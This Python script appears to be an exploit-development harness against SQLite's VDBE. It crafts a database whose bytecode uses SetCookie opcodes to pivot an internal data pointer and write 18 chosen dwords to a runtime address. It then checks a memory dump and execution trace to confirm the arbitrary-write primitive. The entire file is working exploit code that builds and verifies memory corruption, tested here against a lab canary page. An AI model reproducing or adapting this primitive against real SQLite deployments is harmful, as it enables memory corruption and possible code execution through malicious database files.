#!/usr/bin/env python3
"""exp_max.py - static mount (Vdbe resumes at pc=0): 21 opcodes = 1 pivot +
18 SetCookie = 72 contiguous bytes at a runtime address; re-execution counted.

  slot 0      : SetCookie P1=2 P2=301 P3=bswap32(CAN+OFF-36)   (pivot aData low32)
  slots 1..16 : SetCookie P1=2 P2=0..15  P3=bswap32(val_k)     (16 dwords)
  slot 17     : Goto(18)
  slots 18,19 : SetCookie P1=2 P2=16,17                        (2 dwords)
  slot 20     : Halt
"""
import os, sys, struct
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_w80, lab

OFF = 0x10
NW = 18
VALUES = [(0x10101010 + k * 0x01010101) & 0xffffffff for k in range(NW)]
# bytes of each value: [0x10+k] x4 -> bit7 clear, none is 0x01 : framing-safe


def expected_page():
    pg = bytearray(b'\xee' * 0x600)
    for k, v in enumerate(VALUES):
        pg[OFF + 4 * k:OFF + 4 * k + 4] = v.to_bytes(4, 'big')
    return bytes(pg)


def main():
    pay = gen_w80.payload_static(lab.CAN + OFF, VALUES)
    ok, est, out = gen_w80.check(pay)
    print('framing ok=%s est=%d len=%d' % (ok, est, len(out)))
    assert ok
    db = os.path.join(lab.WORK, 's72.db'); outdb = os.path.join(lab.WORK, 'os72.db')
    gen_w80.build_static(db, pay)
    p = lab.run(db, outdb, {'NB_SETCOOKIE': '1', 'W80_DUMP': '1'})
    print(p.stdout.strip()[:140])
    lines = p.stderr.splitlines()
    n301 = sum(1 for l in lines if 'NBSETCOOKIE iDb=2 idx=301' in l)
    print('NBSETCOOKIE idx=301 count = %d  (payload executions)' % n301)
    # the first occurrence after the pivot: print aData sequence
    for l in lines:
        if 'NBSETCOOKIE iDb=2 idx=301' in l or 'NBSETCOOKIE iDb=2 idx=17 ' in l:
            m = l.split('idx=')[1][:40]
            print(' ', l[:110])
            break
    pages = lab.parse_dump(p.stderr)
    got = pages.get('canary1')
    print(lab.hexdump(got, 0, OFF + 4 * NW + 16) if got else 'no dump')
    if got:
        exp = expected_page()
        okw = all(got[OFF + 4 * k:OFF + 4 * k + 4] == v.to_bytes(4, 'big') for k, v in enumerate(VALUES))
        extra = [(i, got[i]) for i in range(0x600) if got[i] != exp[i] and not (OFF <= i < OFF + 4 * NW)]
        print('18 dwords (72 bytes) at CAN+0x%x: %s' % (OFF, 'OK' if okw else 'FAIL'))
        # group extra changed bytes into dwords
        dw = {}
        for i, b in extra:
            dw.setdefault(i & ~3, []).append((i & 3, b))
        print('other changed dwords in canary page: %s' % (
            ', '.join('+%03x: %s' % (a, ' '.join('%d:%02x' % x for x in v)) for a, v in sorted(dw.items())) or 'none'))
    # re-execution trace: how many SetCookie for P2=0..17 with pivoted aData
    piv = False; cnt = 0; after = []
    for l in lines:
        if 'NBSETCOOKIE iDb=2 idx=301' in l:
            piv = True; cnt += 1; after.append('301')
        elif piv and 'NBSETCOOKIE iDb=2 idx=' in l:
            idx = int(l.split('idx=')[1].split(' ')[0])
            if idx < 18:
                cnt += 1
    print('SetCookie (idx<18 or 301) after start = %d -> executions seen' % cnt)
    return 0


if __name__ == '__main__':
    sys.exit(main())
